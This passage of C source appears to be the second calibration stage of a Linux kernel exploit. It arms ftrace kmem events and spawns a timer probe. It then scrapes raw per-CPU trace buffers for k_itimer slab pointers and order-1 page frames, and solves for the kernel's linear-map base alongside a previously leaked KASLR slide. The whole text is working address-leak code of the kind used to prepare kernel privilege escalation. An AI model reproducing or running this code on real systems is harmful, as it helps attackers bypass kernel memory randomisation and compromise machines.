		fprintf(stderr, "[calib_b] error: profile missing timer_link\n");
		return 1;
	}
	if (resolve_slide(argc, argv, &slide)) {
		fprintf(stderr, "[calib_b] error: slide missing, pass --slide <hex> "
			"(use the value printed by calibrate-a)\n");
		return 1;
	}
	site_link = timer_link + slide;
	fprintf(stdout, "[calib_b] slide=%#llx expected call site=%#llx\n",
		(unsigned long long)slide, (unsigned long long)site_link);

	snprintf(n_str, sizeof(n_str), "%d", 4096);
	snprintf(hold_str, sizeof(hold_str), "%d", 1);
	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--probe-n") && i + 1 < argc)
			snprintf(n_str, sizeof(n_str), "%d", atoi(argv[++i]));
		else if (!strcmp(argv[i], "--probe-hold") && i + 1 < argc)
			snprintf(hold_str, sizeof(hold_str), "%d", atoi(argv[++i]));
	}

	calib_disarm();
	set_buffer_kb("65536\n");
	truncate_file(TRACE "/trace");
	if (arm_kmem_event("kmem_cache_alloc") ||
	    arm_kmem_event("mm_page_alloc")) {
		fprintf(stderr, "[calib_b] error: cannot arm kmem_cache_alloc / mm_page_alloc\n");
		calib_disarm();
		return 1;
	}
	if (write_file(TRACE "/events/kmem/rss_stat/enable", "1\n")) {
		fprintf(stderr, "[calib_b] error: cannot enable kmem/rss_stat\n");
		calib_disarm();
		return 1;
	}
	if (page_alloc_selftest(&st_all, &st_1)) {
		(void)force_trigger_arm("mm_page_alloc");
		if (page_alloc_selftest(&st_all, &st_1)) {
			char v[16];
			(void)read_enable("mm_page_alloc", v, sizeof(v));
			fprintf(stderr,
				"[calib_b] error: mm_page_alloc is not recording "
				"(enable=%s, %zu records after %u page faults)\n",
				v, st_all, KICK_RSS_PAGES);
			calib_disarm();
			return 1;
		}
	}
	fprintf(stdout, "[calib_b] selftest: page_alloc=%zu (order1=%zu)\n", st_all, st_1);
	truncate_file(TRACE "/trace");
	write_file(TRACE "/tracing_on", "1\n");

	probe_argv[0] = (char *)"timer_probe";
	probe_argv[1] = n_str;
	probe_argv[2] = hold_str;
	probe_argv[3] = NULL;
	timer_probe_main(3, probe_argv);

	write_file(TRACE "/tracing_on", "0\n");
	write_file(TRACE "/events/kmem/rss_stat/enable", "0\n");

	/* order=1 PFNs come from text trace (pfn is not hashed there) */
	if (collect_order1_pfns(&pfns, &n_pfns)) {
		calib_disarm();
		return 1;
	}
	fprintf(stdout, "[calib_b] order1_pfns=%zu\n", n_pfns);
	/* 必须在 capture_raw() 消费 ring 之前统计，否则文本 trace 已经空了 */
	w_all = count_page_alloc(NULL);

	/* k_itimer virtual addresses come from each CPU's raw pipe, captured concurrently (probe may run on any CPU) */
	for (cpu = 0; cpu < MAX_CPU_RAW; cpu++) {
		snprintf(path_buf[cpu], sizeof(path_buf[cpu]),
			 TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		paths[cpu] = path_buf[cpu];
		npaths++;
	}
	if (sink_init(&sink, TOTAL_CAP)) {
		fprintf(stderr, "[calib_b] error: out of memory\n");
		free(pfns);
		calib_disarm();
		return 1;
	}
	capture_raw(&sink, paths, npaths, 8);
	calib_disarm();
	fprintf(stdout, "[calib_b] raw=%zu bytes\n", sink.len);

	ptrs = calib_scan_kitimer(sink.buf, sink.len, site_link, 0, 1, sizes, n_sizes, &n_ptrs);
	if (!ptrs || !n_ptrs) {
		fprintf(stderr, "[calib_b] error: no matching k_itimer records (slide may be wrong)\n");
		goto fail;
	}

	/* dedupe + take slab pages aligned to 8K (order-1 = 2 pages = 8KB) */
	pages = malloc(n_ptrs * sizeof(uint64_t));
	if (!pages)
		goto fail;
	n_pages = calib_pages_from_ptrs(ptrs, n_ptrs, pages);
	fprintf(stdout, "[calib_b] k_itimer=%zu slab_pages=%zu\n", n_ptrs, n_pages);

	if (!n_pages) {
		fprintf(stderr, "[calib_b] error: no k_itimer slab page decoded (%zu ptrs)\n",
			n_ptrs);
		goto fail;
	}
	if (!n_pfns) {
		fprintf(stderr,
			"[calib_b] error: no order-1 mm_page_alloc in window "
			"(event live, %zu page_alloc records); retry with --probe-n %d\n",
			w_all, atoi(n_str) * 2);
		goto fail;
	}

	best_base = calib_solve_lmap(pages, n_pages, pfns, n_pfns, &best_score);
	if (!best_score) {
		fprintf(stderr, "[calib_b] error: no candidate base hits the order-1 set\n");
		goto fail;
	}

	{
		char slide_str[32];
		snprintf(slide_str, sizeof(slide_str), "0x%llx",
			 (unsigned long long)slide);
		report_page_offset(best_base, best_score, n_pages, slide_str);
	}
	free(pages);
	free(ptrs);
	free(pfns);
	free(sink.buf);
	fprintf(stdout, "[calib_b] done\n");
	return 0;

fail:
	free(pages);
	free(ptrs);
	free(pfns);
	free(sink.buf);
	return 1;
}
